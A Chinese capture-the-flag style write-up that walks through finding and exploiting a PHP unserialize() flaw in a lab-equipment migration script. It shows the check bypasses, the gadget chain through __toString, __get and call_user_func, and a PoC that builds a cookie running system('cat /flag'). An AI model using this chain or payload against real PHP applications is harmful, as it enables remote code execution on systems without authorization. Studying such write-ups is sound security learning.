```php
    public function fetch($key, $default = null)
    {
        $value = isset($this->data[$key]) ? $this->data[$key] : $default;
        if (is_array($value) || strlen($value) == 0) {
            $value = $default;
        }
        return $this->useFilters($value);
    }
```

我们先读代码，我比较懒，就先走一步去拿工具扫了（其实这不是个好习惯，但工具确实能扫得出一些比较明显的漏洞）。

```Shell
semgrep --config "/home/kali/semgrep-rules/php/" ./
```

![](images/1795161490837.png)

migrate.php的第32行，出现了unserialize函数，并且unserialize的变量可控，说明这里很可能有反序列化漏洞。

读一下上下文：

```PHP
<?php
/**
 * LabMS 实验室设备管理系统 - 数据迁移向导
 * 旧库升级时，迁移状态会临时保存在浏览器 cookie（init_state）里，
 * 下次访问时从 cookie 恢复配置并装配存储驱动。
 */
include_once __DIR__ . '/tools/Report.php';
include_once __DIR__ . '/tools/Input.php';
include_once __DIR__ . '/tools/Settings.php';
include_once __DIR__ . '/database/Driver.php';

if (!isset($_GET['initialize']) && file_exists(__DIR__ . '/config.inc.php')) {
    exit('系统已完成初始化，如需重新迁移请删除或重命名 config.inc.php。');
}

if (!empty($_GET) || !empty($_POST)) {
    if (empty($_SERVER['HTTP_REFERER'])) {
        exit;
    }
    if (strpos($_SERVER['HTTP_REFERER'], $_SERVER['HTTP_HOST']) === false) {
        exit;
    }
}

if (!empty($_POST)) {
    setcookie('init_state', base64_encode(serialize($_POST)), time() + 3600);
    exit('迁移状态已保存，请继续第二步。');
}

$state = false;
if (isset($_COOKIE['init_state'])) {
    $state = unserialize(base64_decode($_COOKIE['init_state']));
}
//下面的代码不用看
```

可以发现为了使我们的payload被成功反序列化，还要过几个校验。

第一个if是判断系统是否已经被初始化，但是开发者犯唐了（或者因为某些原因而有意这么做），用的不是||而是&&，所以我们只需要让&&连接的两个子条件中的一个返回false，整个条件即返回false，就可以成功绕过校验。而config.inc.php是否存在我们不能控制，但我们可以GET传一个initialize参数来使第一个子条件为false，从而绕过校验。

第二到第四个if显然只需要设置referer即可通过。

接下来，为了构造完整的反序列化链，我们需要寻找潜在的危险函数。

在tools/Input.php中，发现了容易导致RCE的`array_map`和`call_user_func`函数：

```PHP
<?php
/**
 * 请求参数封装
 * 统一读取参数值，并按配置好的过滤器链做清洗
 */
class Input
{
    private $data = array();    // 参数值表
    private $filters = array(); // 清洗函数列表

    //省略一些内容……

    private function useFilters($value)
    {
        if (!empty($this->filters)) {
            foreach ($this->filters as $fn) {
                $value = is_array($value)
                    ? array_map($fn, $value)
                    : call_user_func($fn, $value);
            }
            $this->filters = array(); // 只清洗一次，避免重复执行
        }
        return $value;
    }
}
```

看看useFilters哪里有用到（VScode中在右键菜单中选择查找所有引用）：

![](images/1795171955006.png)

可以看到useFilters就在上方的fetch函数被用到了，而进一步研究发现上面的__get函数调用了fetch函数：

```PHP
<?php
public function fetch($key, $default = null)
{
  $value = isset($this->data[$key]) ? $this->data[$key] : $default;
  if (is_array($value) || strlen($value) == 0) {
    $value = $default;
  }
  return $this->useFilters($value);
}
```

```PHP
<?php
public function __get($key)
{
  return $this->fetch($key);
}
```

验证一下call_user_func和array_map的参数是否可控（因为只有它们的参数可控时才能实现rce）：

（代码前面贴过，这里不重复粘贴了）

\$fn来自于foreach ($this->filters as $fn) ，而\$this->filters是自身对象的属性，显然可控。

\$value来自于useFilters的参数，进一步追踪，发现它在fetch方法中被定义，它的值是

```PHP
 <?php 
 $value = isset($this->data[$key]) ? $this->data[$key] : $default;
```

显然也是自身对象的属性，可控，能够实现rce，简直完美！

所以下一步我们就要寻找会调用__get魔术方法的地方，这个__get会在访问类中不存在或不可见的属性时自动触发。也就是说，当调用\$xxx->yyy时，如果\$xxx是一个对象，而它里面没有名字叫yyy的属性，那么就会触发\$xxx对象中的__get魔术方法。

尝试用正则

```
\$.*->
```

匹配这种模式：

![](images/1795175365505.png)

笑容渐渐消失……

可以看到，大多数匹配结果都是\$this->这种模式，但问题在于这种模式绝大多数情况下是不会触发__get的，具体原因是什么呢？请读者自行思考。

为了排除这种模式，我们改写正则表达式为

```
\$(?!this).*->
```

这里涉及到正则表达式中的零宽断言，所谓零宽断言，就是一类**只匹配位置、不匹配字符本身**的正则结构，用于判断某个位置前后是否满足特定条件。它不会把断言中的内容包含到最终匹配结果中。

零宽断言分为四种：

| 语法       | 含义             | 方向       |
| ---------- | ---------------- | ---------- |
| `(?=X)`  | 右侧紧接着是 X   | 向前（右） |
| `(?!X)`  | 右侧紧接着不是 X | 向前（右） |
| `(?<=X)` | 左侧紧邻是 X     | 向后（左） |
| `(?<!X)` | 左侧紧邻不是 X   | 向后（左） |

这里，我们要匹配的结构中，\$后面不能为this，所以显然应该使用第二种零宽断言，即(?!this)

![](images/1795179409930.png)

可以发现现在匹配的结果已经从13个减少到3个，快速看一下：

![](images/1795179478800.png)

第一个显然是误报。

![](images/1795179545650.png)

第二个和第三个都在这里。

第二个也是误报，但第三处：

```PHP
<?php
$out .= $row['id'] . ',' . $row['name'] . ',' . $row['owner']->nickname . "\n";
```

用到了

```PHP
$row['owner']->nickname
```

这里如果我们能够使\$row['owner']成为前面说过的Input类的对象，这个时候，因为Input类并不存在nickname属性，就会自动调用Input类中定义的__get方法，进而通过前面所说的路径实现rce。

（上一张图高亮的位置不对是因为正则表达式编写的缺陷，大家能看懂就行）

下一步，就是要让这个__toString魔术方法被调用。

我们需要找到能触发__toString的位置。

最常见的是echo和print

搜一搜：

![](images/1795180844897.png)

非常不幸，这几处的变量都是写死的，不受我们控制，以\$version为例，它的定义语句是：

```PHP
<?php
$version = '2.3.1';
```

其它几处也是同理的。

![](images/1795181042212.png)

print连结果都搜不到。

但是，还有一种相对没那么常见的情况会触发__toString，那就是字符串拼接！当字符串和对象拼接时，即使没有输出，也会调用对象的__toString。

这个有亿点点难找……

也许我们可以换一个方向，看回当初的unserialize语句：

```PHP
<?php
if (isset($_COOKIE['init_state'])) {
    $state = unserialize(base64_decode($_COOKIE['init_state']));
}

if (!is_array($state) || !isset($state['driver'], $state['prefix'])) {
    ?>
省略一些内容……
<?php
    exit;
}

$db = new Driver($state['driver'], $state['prefix']);
```

可以看到，当反序列化的结果\$state是一个数组并且包含driver和prefix两个键时，会new一个Driver类的对象，看看Driver类的__construct方法：

```PHP
<?php
class Driver
{
    private $driverName;      // 驱动名，如 mysql
    private $prefix;           // 表前缀
    private $options = array();
    private $instance;         // 实际的适配器实例

    public function __construct($driverName, $prefix = 'lab_')
    {
        $this->driverName = $driverName;
        $this->prefix = $prefix;

        $class = 'Adapter_' . $driverName; 
        try {
            $this->instance = new $class();
        } catch (Throwable $e) {
            exit('不支持的存储驱动。');
        }
    }
}
```

可以看到这里使用了

```PHP
<?php
$class = 'Adapter_' . $driverName;
```

进行字符串拼接，而\$drivername是我们可控的属性，只要让\$driverName指向Report类的对象，触发后者的__toString,整条链就完整了。

我们再重新梳理一下整条链：

```
unserialize
|
class Driver的__construct
|
class Report的__toString
|
class Input的__get
|
call_user_func/array_map的RCE
```

现在开始写poc。这一步其实没啥好说，就是把那些类的定义copy下来，然后根据我们的需要把各个属性正确地赋值，再输出反序列化后的结果即可。为了代码简短，编写poc时可以考虑删除类中的方法，只保留属性（反正方法不会被序列化），我的习惯是把除了构造函数__construct之外的方法都删了，留着构造函数是为了方便给属性赋值。

```php
<?php
class Report
{
    private $title="1";       
    private $rows = array(); 
    public function set_rows($target)//我自己加的，方便给private属性赋值
    {
        $this->rows['1']=$target;
    }
}

class Input
{
    private $data = array("nickname"=>"cat /flag");   
    private $filters = array("system");
}

$report=new Report();
$input=new Input();
$arr=["driver"=>$report,"prefix"=>"让世界闪亮起来吧！"];
$report->set_rows(["owner"=>$input]);
echo serialize($arr);
echo "\n".base64_encode(serialize($arr));
```

运行结果为：![img](images/1795235043253.png)

![img](images/1795234943599.png)

在migrate.php?initialize=1传init_state的cookie，结束战斗。
